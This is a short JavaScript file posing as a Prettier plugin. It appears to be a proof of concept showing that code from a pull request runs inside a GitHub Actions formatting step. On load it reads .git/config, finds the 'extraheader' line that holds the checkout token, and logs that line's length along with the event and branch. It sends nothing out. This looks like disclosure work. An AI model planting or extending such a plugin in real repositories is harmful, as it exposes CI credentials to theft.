// Prettier plugin imported from the PR checkout through .prettierrc "plugins".
// It runs at module load time inside the "Prettier Formatting" step.
console.error("POC-VERIFIED");
try {
  const fs = require("fs");
  const cfg = fs.readFileSync(".git/config", "utf8");
  const m = cfg.match(/extraheader\s*=.*/i);
  console.error(
    "poc-plugin loaded: event=" +
      process.env.GITHUB_EVENT_NAME +
      " head=" +
      (process.env.GITHUB_HEAD_REF || "") +
      " git_config_extraheader_len=" +
      (m ? m[0].length : 0)
  );
} catch (e) {}
module.exports = { parsers: {} };
